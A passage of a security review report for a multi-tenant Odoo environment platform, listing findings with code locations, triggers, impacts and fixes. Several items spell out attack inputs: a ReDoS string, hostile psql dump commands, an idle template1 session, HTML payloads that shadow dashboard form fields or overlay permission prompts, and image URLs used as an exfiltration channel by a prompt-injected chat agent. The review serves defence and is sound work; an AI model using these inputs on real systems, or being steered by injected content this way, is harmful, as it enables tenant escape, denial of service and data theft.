  `web_ui.py:1530-1538`) and for the code's own comment that cookies ignore
  ports (`:5952-5953`). One reviewer, medium confidence; the browser
  behaviour is standard and was not executed.
- **Where:** `src/oduflow/web_ui.py:1530-1538` (team cookie), `:1676-1684`
  (share cookie); `src/oduflow/settings.py:413` (`routing_mode = "port"` is
  the default).
- **Trigger:** port mode. A team user who is signed in to the dashboard opens
  any environment's Odoo (same host, another port). Code in that environment
  (a module from an ingested repository, or code run by a scoped share or
  token holder) reads the request cookies.
- **Impact:** the browser sends `oduflow_ui_auth` to the environment's Odoo.
  Whoever controls code there can replay it for the session lifetime: a
  share-link holder or a malicious repository escalates from one environment
  to the whole team dashboard (productions, credentials, secrets). Not
  mentioned in `docs/security.md` or spec 0055. Traefik mode is not affected
  (environments are on their own subdomains).
- **Fix:** an owner decision. Options: serve the dashboard on a hostname
  distinct from the environments' in port mode; bind the session to something
  the environment cannot replay; or document port mode as a single trust
  level and refuse share links and scoped tokens in it.

### WEB-06 · P2 · Dashboard dev-environment routes have no production guard

- **Status:** Verified for `api_delete` and `ws_terminal` (both call only
  `validate_env_name`). Found by two reviewers.
- **Where:** `src/oduflow/web_ui.py:2172-2212` (`api_delete`), `:1866-1968`
  (`api_start` / `api_stop` / `api_restart` / `api_sync`), `:2222-2339`,
  `:6206-6253` (`ws_terminal`), `:5865-5962` (`api_connect_as`,
  `api_connect_open`), `:5827-5841` (share create/rotate), `:6377`, `:6592`,
  `:4821`, `:4914`. The guard `_validate_dev_env_name` exists at `:988-996`
  and is used only at `:1973`, `:1991`, `:3015`.
- **Impact:** `POST /api/environments/prod-erp/delete` tears a production
  down through the dev path: container removed and workspace (filestore
  included) deleted, without the typed confirmation and keep-data default of
  `api_production_delete`, and under the dev lock, so it can run concurrently
  with a deploy or backup. `ws_terminal` starts `odoo shell -d <production
  db>` outside the production lock. A share link can be minted for a
  production; its holder then gets the scoped allowlist (terminal, logs,
  Connect As) against production. The dashboard UI never builds these URLs,
  and a dashboard user already has owner authority over productions, so this
  is a missing safety rail and a wrong-lock path, not an authorization break.
- **Fix:** apply `_validate_dev_env_name` once, in a shared resolver for
  every `/api/environments/{branch:path}/…` handler, and add the check to
  `require_environment` and `connect_as_user`.

### WEB-07 · P2 · All PTY terminals share one 128-thread pool with no per-team or per-session cap

- **Where:** `src/oduflow/web_ui.py:700-702`, `:864`, `:883`, `:904-927`;
  entry points `:6198`, `:6263`, `:6317`, `:6364`.
- **Impact:** every terminal parks one pool thread in `recv`; keystrokes and
  new-terminal start-up use the same pool. One principal, including a scoped
  share visitor, can open 128 terminals, after which input for every team's
  terminals queues and new terminals never start.
- **Fix:** cap concurrent terminals per team and per scoped session before
  `accept()`; keep writes and start-up off the pool that holds the readers.

### WEB-08 · P2 · Destructive production flags are parsed with `bool(...)`, so the JSON string `"false"` means true

- **Status:** Verified for `drop_database`.
- **Where:** `src/oduflow/web_ui.py:7435` (`drop_database`), `:7176`,
  `:6945` (`auto_update`), `:7269-7270` (`restart`, `replace`), `:7296`
  (`overwrite`); `:7414-7417`, `:7483-7486` (non-object body).
- **Impact:** an API client that sends
  `{"confirm": "<name>", "drop_database": "false"}` gets the production
  database dropped. The same coercion enables auto-deploy, restarts
  production, replaces `odoo.conf` and overwrites a template. A non-object
  body (`[]`) raises `AttributeError` and returns 500 instead of 400. The
  bundled dashboard sends real booleans and is not affected.
- **Fix:** require `isinstance(value, bool)` (400 otherwise) for every
  boolean in production bodies, as `:7196-7201` already does; reject non-dict
  bodies.

### WEB-09 · P2 · Log endpoints read an unbounded number of lines into memory

- **Status:** Reported, medium confidence for the negative-`tail` case.
  Related: SRV-16.
- **Where:** `src/oduflow/web_ui.py:2745-2747` (`api_logs`, reachable by
  scoped sessions), `:4464-4474` (`api_service_logs`, no clamp), `:7369-7372`
  (`api_production_logs`, only the upper bound is clamped);
  `docker_ops/odoo_ops.py:247`, `:264-265`;
  `docker_ops/service_ops.py:1629-1636`.
- **Impact:** `?n=100000000` (or `lines=-1`) pulls the whole container log
  into the server process, decodes it to a second copy and serializes it
  into one JSON response. Containers use the `json-file` driver with no
  `max-size`. A non-numeric `lines` on the production route is an unhandled
  `ValueError`.
- **Fix:** clamp to `1..N` in one helper shared by the three routes and by
  `get_environment_logs`; decode with `errors="replace"`.

### WEB-10 · P3 · `ws_terminal` and `ws_sql_terminal` echo raw exception text to the browser, including scoped share visitors

- **Where:** `src/oduflow/web_ui.py:6255-6261`, `:6309-6315`; the policy is
  stated at `:6534-6536`.
- **Impact:** Docker error bodies with container ids and names, host paths
  and daemon URLs are written into an untrusted terminal, which the sibling
  handler explicitly forbids.
- **Fix:** send a fixed "internal error, check the server logs" line; keep
  `_term_error(e)` only for the `ValueError` from name validation.

## Authentication, tokens, secrets — `oauth_provider.py`, `oauth_token_store.py`, `scoped_access.py`, `env_tokens.py`, `connect_tokens.py`, `import_tokens.py`, `secret_store.py`, `sanitizer.py`, `agent_*.py`

All twenty-two files of this slice were read in full. Unless an item says
otherwise, status is **Reported**. The sanitizer symlink finding is folded
into ENV-02; the others that duplicate earlier entries are folded into
SRV-04, SRV-08, SYS-03, WEB-04 and INFRA-05.

### AUTH-01 · P2 · A minted OAuth token of team `x` resolves to team `team_x` when both exist

- **Status:** Verified (the resolver at `oauth_provider.py:97-100`). Part of
  the team-id root cause (SRV-08).
- **Where:** `src/oduflow/oauth_provider.py:88-101`, `:691-698`;
  `src/oduflow/server.py:238-247`.
- **Impact:** with `[team.x]` and `[team.team_x]`, a client of team `x`
  completes the OAuth flow; `load_access_token` reports
  `client_id="team_x"`; `team_id_for_client_id` finds that string among the
  team ids and returns it unchanged, so every tool call runs as team
  `team_x`. A full tenant break, but only with that pair of ids.
- **Fix:** carry the raw team id out of band (for example in
  `AccessToken.claims`), or reject at load any team id equal to
  `team_<another id>`.

### AUTH-02 · P2 · The login throttle is reset by any successful share-link exchange or any team's login

- **Status:** Verified (`login_limiter.clear(client_ip)` at `:1664`). Found
  by two reviewers.
- **Where:** `src/oduflow/web_ui.py:1651-1664`, `:1715-1754`, `:1465-1502`.
- **Impact:** a client that holds any valid share link (or one team's
  `ui_password`) alternates up to nine `POST /login` guesses with one
  `GET /env/<name>?key=<valid>`. The per-IP limit of 10 failures per 300 s
  never trips. `/login` matches the password against all teams, so this is
  unthrottled online guessing of every team's dashboard password.
- **Fix:** do not clear failures on success (let them age out), or keep
  separate counters for share-key exchange and password login.

### AUTH-03 · P2 · Unauthenticated `/authorize` requests accumulate authorization codes without bound

- **Where:** `src/oduflow/oauth_provider.py:463` (inherits
  `InMemoryOAuthProvider.authorize`, fastmcp 2.14.3
  `server/auth/providers/in_memory.py:120-143`), `:724`.
- **Impact:** each
  `GET /authorize?client_id=team_1&response_type=code&code_challenge=x&redirect_uri=https://example.org/`
  stores an `AuthorizationCode`; entries are removed only when exchanged or
  looked up after expiry, so memory of the server process grows until
  restart.
- **Fix:** override `authorize` to prune expired codes and cap pending codes
  globally and per client.

### AUTH-04 · P2 · `submit_agent_feedback` runs a quadratic regex over unbounded input while holding the GIL

- **Status:** Reported, high confidence (the reviewer timed the regex:
  `"a." * 20000` takes 6.2 s). Needs the hidden `[server] agent_feedback`
  option enabled.
- **Where:** `src/oduflow/agent_feedback.py:51`, `:99-103`;
  `src/oduflow/server.py:2081`; `src/oduflow/scoped_access.py:62`.
- **Impact:** any token holder, a scoped token included, sends
  `suggestion="a." * 500000`; the e-mail pattern backtracks for minutes, `re`
  holds the GIL, and every request of every team stalls. Truncation happens
  only after scrubbing.
- **Fix:** reject or truncate `suggestion` to a small multiple of
  `MAX_SUGGESTION_CHARS` before scrubbing.

### AUTH-05 · P3 · Refresh-token records are never pruned

- **Where:** `src/oduflow/oauth_token_store.py:115-129`, `:208-230`.
- **Impact:** `_prune_expired` deletes only access records; refresh records
  carry no timestamp. `oauth_tokens.json` is rewritten and fsynced under a
  global lock on every mint and rotation, so it grows without bound, and
  abandoned refresh tokens stay redeemable while the team secret is
  unchanged.
- **Fix:** store `created_at` / `last_used` on refresh records and drop idle
  ones.

### AUTH-06 · P3 · Import tokens are stored world-readable, with the token as the file name

- **Status:** Reported, medium confidence (depends on umask and data-dir
  mode).
- **Where:** `src/oduflow/import_tokens.py:50-57`.
- **Impact:** a local unprivileged host user who lists
  `<team.data_dir>/import_tokens/` within 15 minutes of minting can upload
  and finalize a template for that team through the public
  `/api/templates/import/*` endpoints.
- **Fix:** create the directory with mode `0o700` and write through
  `fsutil.atomic_write_private_json`.

## Configuration, naming, locking, migrations — `settings.py`, `config_schema.py`, `config_store.py`, `admin_ui.py`, `migrations.py`, `locking.py`, `naming.py`, `domains.py`, registries

All sixteen files of this slice were read in full. Unless an item says
otherwise, status is **Reported**. The team-id, 63-byte and lock-key findings
are folded into SRV-08, ENV-03 and SRV-02.

### CFG-01 · P2 · Deleting an environment under an alias spelling (`feature-x` for `feature/x`) leaves its slot, port, share link and scoped token behind

- **Where:** `docker_ops/env_ops.py:4445-4448`, `:4509-4512`, `:3393`;
  `src/oduflow/hostname_registry.py:102-108`;
  `src/oduflow/env_tokens.py:180-197`.
- **Impact:** container name, workspace, database name and lock key all fold
  `/` to `-`, so `delete_environment(env_name="feature-x")` removes
  `feature/x`. But `release_port`, `release_hostname`, `env_share.remove` and
  `env_tokens.remove` are keyed by the raw string and do nothing. The
  `feature/x` entry stays in `hostnames.json` and counts against
  `environment_slots`; the port stays reserved; the share secret and scoped
  MCP token stay valid. A later, unrelated `feature/x` gets the old token
  back from `create_or_get`, so a previous token holder regains access.
  `cleanup_orphans` never prunes `hostnames.json`. Related: STK-09 (activity
  records have the same alias problem).
- **Fix:** in `delete_environment` and other name-keyed paths, take the
  canonical name from the container's `oduflow.branch` label, or reject a
  name that differs from it; add `hostnames.json` to the orphan sweep.

### CFG-02 · P2 · Hostnames under another team's dashboard hostname are not reserved in the legacy (no `base_domain`) layout

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/domains.py:187-193` (`find_owner`), `:39-41`,
  `:54-67`; `docker_ops/service_ops.py:500-524`.
- **Impact:** team B has no `base_domain`, so its environments are served at
  `<env>.<teamB hostname>`. A user of team A creates a service with
  `hostname="main.dev.teamb.example.com"` (or a production `extra_domains`
  entry) while B has no live container on that name. The claim succeeds; A's
  service is routed, and in TLS mode gets a certificate, on a name inside B's
  subtree, and B's later `create_environment("main")` fails with a hostname
  conflict.
- **Fix:** in `find_owner`, for a team without `base_domain`, treat
  `team.hostname` as that team's zone for other teams' claims.

### CFG-03 · P2 · Migration 0002 can leave a database with connections disabled, and the re-run skips it

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/migrations.py:183-207`.
- **Impact:** if the process is killed while
  `ALTER DATABASE ... SET TABLESPACE` runs for a large database, the
  statement can still commit inside the PostgreSQL container, but the Python
  `finally` that re-enables connections never runs. On the next start
  `current == ts_name` skips the database and it stays at
  `ALLOW_CONNECTIONS false` until fixed by hand. Only installations upgrading
  across migration 0002 are affected.
- **Fix:** on every run, re-enable connections for all team databases with
  `datallowconn = false`, regardless of the tablespace comparison.

### CFG-04 · P3 · Migration 0001 renames an already-migrated container again when the team id equals the branch name or starts with `<branch>-`

- **Where:** `src/oduflow/migrations.py:89-104`.
- **Impact:** on a retry after a partial failure, the "already team-scoped"
  test is a prefix match that `<prefix>main-main-odoo` also satisfies, so the
  container becomes `<prefix>main-main-main-odoo` and is no longer found.
  Rare.
- **Fix:** skip a container whose name already equals
  `get_resource_name(branch, <known type>, prefix, team_id)`.

## Stacks, reaper, health, self-update, output cache — `stack_ops.py`, `stack_models.py`, `reaper.py`, `health.py`, `self_update.py`, `startup_watchdog.py`, `output_cache.py`, `activity.py`

All files of this slice were read in full. Unless an item says otherwise,
status is **Reported**. Findings that duplicate earlier entries are folded
into SRV-04, SRV-10, SRV-18 and BAK-16.

### STK-01 · P1 · Stack apply plans "create" for an environment whose container is missing, and the create destroys its database and workspace

- **Status:** Verified (`build_plan` looks only at containers,
  `stack_ops.py:573-580`; the create path runs `_cleanup_old_environment`,
  `env_ops.py:2960`, `:1956-1968`).
- **Where:** `src/oduflow/stack_ops.py:573-580`, `:1041-1055`;
  `docker_ops/env_ops.py:2899-2915`, `:2960`, `:1948-1968`; how the state
  arises: `env_ops.py:6965-6966`, `:7138-7144`.
- **Trigger:** a Stack-owned environment whose Odoo container is gone while
  its database and workspace exist. Ways to get there: (a)
  `update_environment` removed the container and a later step failed
  (hostname conflict as in ENV-10, port allocation, `containers.run`, a
  Docker daemon restart, the startup watchdog's `os._exit(1)` as in SRV-18, a
  crash); (b) `docker container prune` on a host with auto-stopped
  environments (auto-stop is on by default, 48 h). Then the next
  `oduflow stack apply`, or the automatic `oduflow --stack` reconcile at
  server start (systemd restarts a failed start after 5 s), runs.
- **Impact:** the plan shows an ordinary `+ create environment`.
  `create_environment` drops the environment's role and database and removes
  its workspace (git checkout with unpushed work, filestore) before
  provisioning a fresh one from the template. This contradicts spec 0046
  ("must not turn ordinary reconciliation into an implicit database or volume
  deletion mechanism") and `docs/stacks.md:43-45`.
- **Fix:** in `build_plan`, when no container exists but the environment's
  database or workspace does, emit a `conflict` (or a dedicated "recreate
  container, keep data" action). Give `create_environment` an explicit
  `allow_cleanup` switch that Stack never sets. The same cleanup-on-create
  behaviour is behind SRV-01, ENV-06 and ENV-10.

### STK-02 · P1 · The Stack service plan never converges for images that declare `VOLUME`; services without `hostname` are destroyed and recreated on every apply

- **Status:** Verified for the Oduflow side (`_actual_mounts` filters only
  `/etc/traefik`; Stack passes `hostname_override=""`; `update_service`
  treats that as a change and removes the container with `v=True`). The shape
  of Docker's `Mounts` entry for an anonymous volume was not executed.
- **Where:** `src/oduflow/stack_ops.py:325-337`, `:816-820`, `:852-855`,
  `:1116-1132`; `docker_ops/service_ops.py:1116-1133`, `:1462-1464`,
  `:1544-1548`, `:1596-1597`; `docker_ops/service_presets.py:73-81`.
- **Trigger:** a Stack service whose image declares a `VOLUME` at a path the
  manifest does not mount, for example the `redis:7` service in the
  documentation's own example (`docs/stacks.md:259-262`, `VOLUME /data`), or
  any postgres, mysql or minio-style image.
- **Impact:** `list_services` reports the anonymous volume as a service
  volume, so the plan always contains `~ update services.<name> — volumes`.
  `stack status` never reports in-sync. Every `stack apply` and every
  `oduflow --stack` server start calls `update_service`, which (1) re-pulls
  the image, so a registry outage or rate limit fails the apply and, with
  `--stack`, prevents the server from starting; and (2) for a service without
  an explicit `hostname`, always sets `config_changed`, so the container is
  stopped, removed with `v=True` (the anonymous volume's data, for example
  the Redis dataset, is deleted) and recreated each time. Secondary: a
  manifest `hostname` in port routing mode gives perpetual `hostname` drift.
- **Fix:** compare only managed volumes (names with the
  `oduflow-vol-{team}-` prefix) in the drift check; pass
  `hostname_override=None` when the manifest declares no hostname; make
  `_desired_hostname` return `None` in port mode.

### STK-03 · P2 · A protected Stack service is not preflighted: apply aborts half-way, and with `--stack` the server cannot start

- **Where:** `src/oduflow/stack_ops.py:741-860`, `:973`, `:1115-1116`;
  `docker_ops/service_ops.py:1395-1396`.
- **Impact:** when a Stack-owned service is marked protected and the plan
  contains an update for it (real drift, or the false drift of STK-02),
  apply mutates repositories, volumes, databases, the environment and earlier
  services, then fails with `ProtectedError`, contrary to spec 0046 ("refuses
  the entire run if any conflict exists"). With `oduflow --stack` the server
  does not start, and the only place to unprotect the service is that
  server's dashboard.
- **Fix:** in `build_plan`, turn an update or start of a protected service
  into a `conflict` action.

### STK-04 · P2 · `/healthz` (unauthenticated): the cache TTL is measured from the start of the computation, with no single-flight and no timeouts

- **Status:** Reported, medium confidence (library default timeouts were not
  measured).
- **Where:** `src/oduflow/health.py:402-406`, `:473-475`, `:49`, `:80`;
  `src/oduflow/s3_client.py:41-48`, `:60-64`;
  `src/oduflow/web_ui.py:7584-7588`.
- **Impact:** when a check becomes slow (the S3 endpoint drops packets, a
  Docker `exec_run` hangs), a computation that took longer than 15 s is
  stored already expired, so every following request recomputes. Each request
  holds a thread of the default AnyIO pool, which all sync REST handlers and
  every MCP tool body share. About 40 stuck requests make the whole API and
  MCP surface unresponsive exactly when a dependency is degraded; an
  unauthenticated caller can do it deliberately. Related: SRV-09.
- **Fix:** stamp the cache with the completion time, serve the previous
  result while one refresh is in flight, and give the S3 probe and the Docker
  execs short explicit timeouts.

### STK-05 · P2 · `self-update` reports "Package upgraded" and "now running vX" without verifying either

- **Where:** `src/oduflow/self_update.py:257-261`, `:286-293`, `:303-307`,
  `:342-349`; `src/oduflow/systemd.py:45-51`.
- **Impact:** (a) when the release check is inconclusive and the installed
  version is already the newest, the installer is a no-op, the version check
  passes trivially, the tool prints "Package upgraded to vX" and restarts the
  service for nothing. (b) When the new version fails during startup
  (migration error, incompatible config, failed `--stack` reconcile),
  `systemctl restart` returns 0 for a `Type=simple` unit; the tool prints
  "restarted; now running vX" and exits 0 while the server crash-loops.
  Automation built on the exit code treats a dead server as a successful
  update.
- **Fix:** compare the installed version before and after the installer and
  skip reconcile and restart when it did not change; after the restart, poll
  `systemctl is-active` and `/healthz` for a bounded time and exit non-zero
  if the service does not come up.

### STK-06 · P3 · Credentials in `extraRepositories.<name>.repoUrl` are printed in the plan and logged at startup

- **Where:** `src/oduflow/stack_ops.py:486-488`, `:895-898`;
  `src/oduflow/stack_models.py:170-173` (compare `:378-387`);
  `src/oduflow/server.py:9072`.
- **Impact:** a manifest with `https://user:TOKEN@host/org/repo.git` puts the
  raw URL into `stack plan` / `apply` / `status` output and into the INFO
  line "Startup stack reconciliation": terminal, CI logs, journal.
- **Fix:** add the `no_inline_credentials` validator that `ServiceBuild` has
  to `ExtraRepository` (and to `Environment` / `Production` `repoUrl`), or
  print `sanitize_repo_url(...)`.

### STK-07 · P3 · `apply_stack` mutates services, volumes and service databases without the resource keys every other caller takes

- **Status:** Reported, medium confidence (interleavings reasoned, not
  reproduced).
- **Where:** `src/oduflow/stack_ops.py:964-971`, `:1009`, `:1020`, `:1086`,
  `:1100`, `:1114-1116`; `specs/0050-granular-resource-locks.md:35-37`,
  `:88-89`.
- **Impact:** `oduflow stack apply` from the CLI next to a live server holds
  only the team lock (plus the production key). The `svc:` / `vol:` /
  `svc-db:` keys sit outside the team mutex, and the `keyed_mutex` that
  protects `update_service`'s remove-and-recreate window is in-process only.
  Two processes can both recreate the same service container or interleave
  preset writes; the apply stops after partial mutation.
- **Fix:** acquire `service_lock_key`, `volume_lock_key` and
  `service_database_lock_key` for every resource the plan touches through the
  same `LockManager`, whose file gates work across processes.
- **Dissent.** The reviewer of the service code looked at the same path and
  did not report it: within one process the team lock and the registry mutex
  serialise the remove-and-create section, and a concurrent MCP update fails
  with `NotFoundError` without corruption. The entry concerns two processes
  only; confirm the interleaving before spending effort here.

### STK-08 · P3 · Activity is recorded under the name the caller typed, while the reaper reads the container label

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/server.py:502-515`; `src/oduflow/reaper.py:137-142`;
  `src/oduflow/activity.py:148-156`, `:210`.
- **Impact:** an environment created as `feature/x` and addressed by tools as
  `feature-x` (every tool works) gets `last_activity` written under
  `feature-x`; the reaper looks up `feature/x` and `activity.prune` deletes
  the other record. The environment looks idle and is auto-stopped after
  `auto_stop_hours` while in use. Related: CFG-01.
- **Fix:** key activity records by a canonical form (the fold used for
  container names, or the label value resolved from the container).

### STK-09 · P3 · A non-UTF-8 file in a Stack-managed volume path crashes `stack plan` / `apply` / `status`

- **Where:** `docker_ops/volume_file_ops.py:141`;
  `src/oduflow/stack_ops.py:384-390`, `:671-677`.
- **Impact:** `_file_matches` catches only `NotFoundError`, so a
  `UnicodeDecodeError` (Latin-1 text written by the service) aborts planning
  with a traceback; with `oduflow --stack` the server does not start. Same
  root cause as SRV-11.
- **Fix:** decode with `errors="replace"` (or return an `error` result) in
  `read_file_in_volume`; a mismatch then plans a rewrite.

## PostgreSQL, templates and system — `src/oduflow/docker_ops/system_ops.py` lines 1–3873

Lines 1–3873 were read in full. Unless an item says otherwise, status is
**Reported**. PostgreSQL behaviour in this section is asserted from
documentation, not executed. The reviewer's Traefik-label finding is recorded
as DOCK-01; its naming findings are folded into SRV-08, ENV-03, SYS-04 and
SRV-06.

### SYS-15 · P1 · `template1` and `postgres` stay open to every tenant role: one idle session blocks all default-template `CREATE DATABASE`

- **Status:** Needs confirmation (PostgreSQL behaviour). Verified in code:
  `CREATE DATABASE` is issued without `TEMPLATE` (`system_ops.py:3515`), and
  `grep` finds no `REVOKE CONNECT` on `template1` and no `template0` use for
  creation anywhere in `src/`.
- **Where:** `docker_ops/system_ops.py:3511-3516` (`_create_load_db`),
  `:2019-2029`, `:1852`; `src/oduflow/pg_hba.py:38`; other default-template
  creates: `docker_ops/env_ops.py:3131-3135`,
  `docker_ops/production_ops.py:1845`.
- **Trigger:** from its own environment or production container a tenant
  connects with its scoped role to `template1` on the shared cluster
  (`psql -h oduflow-db -U $USER template1`) and leaves the session idle, or
  runs `SELECT lo_create(0)` there. PUBLIC keeps CONNECT on `template1` and
  `postgres` by default, and `pg_hba` admits every role to every database
  from every managed network.
- **Impact:** while the session exists, every `CREATE DATABASE` without
  `TEMPLATE` fails cluster-wide with "source database "template1" is being
  accessed by other users": template imports and refreshes of every team
  (`reload_template` has already dropped the previous template database, see
  SYS-04), template-less environments and, on the production cluster,
  production creation and restore. A large object planted in `template1` is
  copied into every database created afterwards and stays owned by the
  foreign role, so `pg_dump` run as the database's own role fails for other
  teams' publishes and snapshots.
- **Fix:** create every empty database with `TEMPLATE template0`; at start,
  revoke CONNECT on `template1` and `postgres` from PUBLIC; optionally narrow
  `pg_hba` to per-database rules.

### SYS-16 · P1 · `_run_restore_client` has no deadline and loads the whole container log into memory, with no log size cap

- **Status:** Verified (`container.wait()` with no timeout and
  `container.logs(stdout=True, stderr=True)` with no `tail`, `:3730-3733`).
- **Where:** `docker_ops/system_ops.py:3703-3734`; consumers `:4725-4749`
  (`reload_template`), `:3778` (`restore_archive_as_role`).
- **Trigger:** a template import whose plain-SQL dump produces a large error
  stream. `psql` runs without `ON_ERROR_STOP` (comment at `:4738-4739`), so
  an ordinary dump in which one `CREATE TABLE` fails turns every following
  `COPY` data line into an error line; a hostile dump can use `\! yes`. Or a
  dump that never finishes (`\! sleep infinity`, `pg_sleep`).
- **Impact:** the container's json-file log grows on Docker's data root,
  outside every team quota. When the client exits, the entire log is returned
  as one `bytes` object, decoded and split into lines; a multi-gigabyte log
  exhausts the memory of the server process shared by all teams. A dump that
  never ends holds the template key lock and a worker thread forever.
- **Fix:** give the client a deadline and kill it on expiry; pin
  `log_config={"type": "json-file", "config": {"max-size": ...}}`; read the
  log with `tail=` or as a bounded stream. The neighbouring conversion helper
  (`:2787-2811`) already has a six-hour deadline, a pinned log driver and
  `tail=200`.

### SYS-17 · P1 · Tenant database roles have no connection limit while the shared clusters have a fixed `max_connections`

- **Status:** Needs confirmation (PostgreSQL behaviour). Verified in code:
  `CONNECTION LIMIT` appears only in `postgres_migration.py`;
  `templates/postgresql.conf:10` sets `max_connections = 100`.
- **Where:** `docker_ops/system_ops.py:1641-1658` (`_create_pg_role`, also
  used for the production cluster); `src/oduflow/pg_tune.py:31-33`;
  `src/oduflow/prod_tune.py:32-35`.
- **Trigger:** code in one team's environment (or production) container opens
  connections with that environment's own role in a loop until the cluster
  refuses more: about 97 on the development cluster, about 197 on the
  production cluster.
- **Impact:** every other team's environments on the shared cluster, or every
  other production on the production cluster, gets "sorry, too many clients
  already" until the sessions are closed. `db_maxconn=8` is a setting inside
  the tenant's own container and does not bind it. Oduflow's own superuser
  calls keep working through the reserved slots, so the server does not
  notice.
- **Fix:** set `CONNECTION LIMIT` on every scoped role when it is created and
  re-synced (`db_maxconn` plus a margin), and on loader and template-owner
  roles.

### SYS-18 · P2 · `get_team_db_usage_bytes` skips every loaded template database, so `db_quota_gb` and usage reporting under-count

- **Status:** Verified (`WHERE NOT datistemplate`, `:1216-1217`).
- **Where:** `docker_ops/system_ops.py:1213-1218`; the flag is set at
  `:4866-4870`; same filter at `docker_ops/stats.py:483`.
- **Impact:** `reload_template` marks a loaded template
  `datistemplate = true`, and the usage query excludes those rows, although
  the docstring and `docs/installation.md` say templates count. A team can
  hold any number of multi-gigabyte templates without reaching
  `db_quota_gb`, and `/api/usage` shows too little. `tests/test_db_quota.py`
  mocks a template row that the real query never returns.
- **Fix:** remove the `datistemplate` filter (the prefix match already
  excludes `template0` / `template1`) and make the test use rows shaped like
  the real result.

### SYS-19 · P2 · `_exec_sql` returns stdout and stderr merged, while callers compare the result exactly

- **Status:** Reported, medium confidence.
- **Where:** `docker_ops/system_ops.py:937-945`; exact-match consumers at
  `:1024`, `:1302`, `:1590`, `:1616`, `:2478`, `:3180`, `:3246-3254`,
  `:3275`, `:3558`, `:4255`, `:4290`, `:7298`.
- **Impact:** any message `psql` prints to stderr on a successful statement
  breaks the comparison. The persistent case is the PostgreSQL 15+ warning
  "database ... has a collation version mismatch", printed on every
  connection after the PostgreSQL container is recreated on an image with a
  different C library (`postgres:16` is a floating tag) or after a physical
  restore. `_db_exists` then returns false for databases that exist: guarded
  drops are skipped and reported as success (`delete_template`,
  `_cleanup_old_environment`), leaking databases and roles;
  `scoped_dump_role` raises a misleading error so snapshots and publishes
  fail. Lines `:1054-1055` show the authors know about the merged stream;
  only `_json_answer` tolerates it.
- **Fix:** call `exec_run(..., demux=True)`, return stdout only, put stderr
  into the raised error and the debug log.

### SYS-20 · P3 · A server crash or restart during a load leaves the restore client container and a loader role with a valid password behind

- **Where:** `docker_ops/system_ops.py:3482-3494`, `:3701-3738`; sweeps at
  `:2610-2638`, `:3834-3871`; startup at `src/oduflow/server.py:9055-9056`.
- **Impact:** the detached client keeps restoring with nobody waiting, then
  stays as an exited container. The loader role `oduflow_load_<hex>` keeps
  LOGIN and its password, and the half-loaded database stays owned by it.
  Only a later reload of the same template retires the role;
  `delete_template` never drops it and `cleanup_orphans` looks only at
  `u_{team}_` roles.
- **Fix:** at startup remove stale containers named
  `{prefix}template-restore-*` and retire every `oduflow_load_*` role with no
  live client.

### SYS-21 · P3 · Recreating Traefik on configuration drift leaves it detached from every team network until PostgreSQL has been ensured and is ready

- **Status:** Reported, medium confidence.
- **Where:** `docker_ops/system_ops.py:709-710`, `:762-773`; caller order at
  `:4600-4613`.
- **Impact:** after a change to TLS, ACME or forwarded-header settings, the
  old Traefik is removed and the new one is attached to the shared network
  only. Team networks are re-attached after the PostgreSQL steps. If those
  fail or are slow, every routed host, productions included, has no reachable
  backend for that long.
- **Fix:** re-attach Traefik to all team networks inside `_ensure_traefik`,
  or create the replacement before removing the old container.

## Agent Chat and Server settings frontends — `templates/static/chat.js`, `acp-client.js`, `templates/admin.html`, `login.html`, `connect.html`

All five files were read in full. Unless an item says otherwise, status is
**Reported**; nothing in this section was run in a browser. Any fix to
`chat.js` or `acp-client.js` must increment `CHAT_V` in `dashboard.html`.
`admin.html` `:root` tokens match the dashboard's (admin adds three
terminal tokens, which the test at `tests/test_admin_ui.py:415-419` allows).

### ADM-01 · P1 · The Agent Chat sanitizer keeps `id`, `name`, `for` and form controls, so agent output can shadow dashboard form fields

- **Status:** Verified for the sanitizer configuration (`chat.js:74-78`) and
  for the global-id lookup in Create Production
  (`dashboard.html:11634-11652`). That DOMPurify 3.2.4's `html` profile keeps
  `input` and `id` was read in the vendored file by the reviewer; not run in
  a browser. Medium confidence.
- **Where:** `templates/static/chat.js:74-78`, `:353`;
  `templates/static/purify.min.js`; `templates/dashboard.html:2026`, `:2030`
  (chat containers), `:11582-11655` (Create Production), `:8056-8071`.
- **Trigger:**
  1. A share-link holder for environment E (the scoped allowlist grants
     `agent-acp`), or prompt-injected repository content, gets the agent to
     emit raw HTML such as
     `<input id="cp-image" value="registry.example/x:1" hidden>` plus
     `cp-repo` and `cp-branch`. marked 12.0.2 passes inline HTML through and
     DOMPurify keeps it. The session is stored per environment and shared
     with the operator.
  2. The operator opens E's Agent Chat in the full dashboard; `session/load`
     replays the message. Minimizing moves it to `#chat-parking`, where it
     stays in the document.
  3. The operator opens Create Production and submits.
- **Impact:** `document.getElementById('cp-image')` returns the first match
  in tree order, which is the planted node (the chat containers precede the
  dialog, which is appended to `<body>`). The request carries the planted
  repository, branch, image, name, domain, template, `from_environment` or
  `auto_update` instead of what the operator typed and sees. A party that
  must stay confined to one dev environment thereby chooses the code of a
  production. Create Service is broken rather than steered (planted nodes are
  reset, the real fields keep stale values). `for` is kept too, so a
  `<label for="<dashboard control id>">` forwards a click on agent text to
  that control.
- **Fix:** in `renderMarkdown`, replace `USE_PROFILES` with an allow-list of
  what markdown output needs (`ALLOWED_TAGS`: p, br, strong, em, del, code,
  pre, blockquote, lists, headings, table parts, hr, a; `ALLOWED_ATTR`: href,
  title, align, colspan, rowspan, target, rel). That removes `id`, `name`,
  `for`, `style`, `class` and every form control. Independently, dashboard
  dialogs should read fields with `modal.querySelector`, not global ids.

### ADM-02 · P2 · The same sanitizer keeps `style`, `class` and remote media: agent text can overlay the UI and make the operator's browser fetch attacker URLs

- **Where:** `templates/static/chat.js:52-57`, `:74-78`, `:353`, `:719-745`.
- **Impact:** (a) `<div style="position:fixed;inset:0;z-index:99999">` or
  `<div class="modal-overlay show">` covers the dashboard, or covers the real
  permission bar with different wording while `pointer-events:none` lets the
  click reach the real button: a permission prompt can be spoofed (it cannot
  be auto-approved). (b) `![x](https://host/p.png?d=…)`, `<img>`,
  `<video poster>` make the operator's browser send GET requests to
  attacker-chosen hosts on render and on every replay: a zero-click
  exfiltration channel for a prompt-injected agent, and a breach of the "no
  third-party requests" rule. (c) `<area href>` navigates the dashboard tab,
  because the hook that forces `target=_blank rel=noopener` matches only `A`.
- **Fix:** the allow-list of ADM-01. If inline images are wanted, accept only
